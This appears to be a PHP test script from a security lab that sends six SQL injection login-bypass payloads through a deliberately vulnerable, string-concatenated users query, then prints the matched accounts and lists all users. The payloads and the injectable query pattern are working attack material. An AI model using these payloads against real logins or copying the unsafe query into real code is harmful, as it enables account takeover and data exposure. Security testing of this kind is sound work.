<?php
/**
 * SQL Injection Test Script
 * Tests various SQL injection payloads against the login endpoint
 */

require_once 'config.php';

echo "<h1>SQL Injection Test Results</h1>";
echo "<p>Testing API endpoint: /api/index.php?endpoint=login</p>";
echo "<hr>";

// Test cases from VULNERABILITY_TEST_CASES.md
$test_cases = [
    [
        'name' => 'Test 1: Simple OR bypass (most reliable)',
        'username' => "admin' OR '1'='1",
        'password' => "admin' OR '1'='1"
    ],
    [
        'name' => 'Test 2: OR 1=1 with double dash comment',
        'username' => "admin' OR 1=1-- ",
        'password' => 'anything'
    ],
    [
        'name' => 'Test 3: User-specific bypass with comment',
        'username' => "testuser'-- ",
        'password' => ''
    ],
    [
        'name' => 'Test 4: Universal OR true',
        'username' => "' OR '1'='1",
        'password' => "' OR '1'='1"
    ],
    [
        'name' => 'Test 5: Admin OR true (no comment)',
        'username' => "admin' OR 1=1 OR '",
        'password' => 'x'
    ],
    [
        'name' => 'Test 6: Empty string bypass',
        'username' => "' OR ''='",
        'password' => "' OR ''='"
    ]
];

$conn = getDBConnection();

foreach ($test_cases as $test) {
    echo "<div style='background: #f5f5f5; padding: 15px; margin: 15px 0; border-left: 4px solid #4CAF50;'>";
    echo "<h3>{$test['name']}</h3>";
    echo "<strong>Username:</strong> <code>" . htmlspecialchars($test['username']) . "</code><br>";
    echo "<strong>Password:</strong> <code>" . htmlspecialchars($test['password']) . "</code><br><br>";
    
    // Simulate the vulnerable query
    $identity = $test['username'];
    $password = $test['password'];
    
    $sql = "SELECT id, username, email, role FROM users 
            WHERE (email = '$identity' OR username = '$identity') 
            AND password = '$password'";
    
    echo "<strong>Generated SQL:</strong><br>";
    echo "<code style='display:block; background: #fff; padding: 10px; margin: 10px 0; border: 1px solid #ddd;'>";
    echo htmlspecialchars($sql);
    echo "</code>";
    
    $result = mysqli_query($conn, $sql);
    
    if ($result) {
        $num_rows = mysqli_num_rows($result);
        if ($num_rows > 0) {
            echo "<div style='color: #4CAF50; font-weight: bold;'>✓ SUCCESS - Logged in as:</div>";
            while ($row = mysqli_fetch_assoc($result)) {
                echo "<ul>";
                echo "<li>User ID: {$row['id']}</li>";
                echo "<li>Username: {$row['username']}</li>";
                echo "<li>Email: {$row['email']}</li>";
                echo "<li>Role: {$row['role']}</li>";
                echo "</ul>";
            }
        } else {
            echo "<div style='color: #f44336; font-weight: bold;'>✗ FAILED - No rows returned</div>";
        }
    } else {
        echo "<div style='color: #ff9800; font-weight: bold;'>⚠ SQL ERROR:</div>";
        echo "<code>" . htmlspecialchars(mysqli_error($conn)) . "</code>";
    }
    
    echo "</div>";
}

mysqli_close($conn);

echo "<hr>";
echo "<h3>Direct Database Query Test</h3>";
echo "<p>Testing if users exist in database:</p>";

$conn = getDBConnection();
$check_sql = "SELECT id, username, email, role FROM users";
$result = mysqli_query($conn, $check_sql);

if ($result) {
    echo "<table border='1' cellpadding='10' style='border-collapse: collapse;'>";
    echo "<tr><th>ID</th><th>Username</th><th>Email</th><th>Role</th></tr>";
    while ($row = mysqli_fetch_assoc($result)) {
        echo "<tr>";
        echo "<td>{$row['id']}</td>";
        echo "<td>{$row['username']}</td>";
        echo "<td>{$row['email']}</td>";
        echo "<td>{$row['role']}</td>";
        echo "</tr>";
    }
    echo "</table>";
} else {
    echo "<p style='color: red;'>Error: " . mysqli_error($conn) . "</p>";
}

mysqli_close($conn);
?>
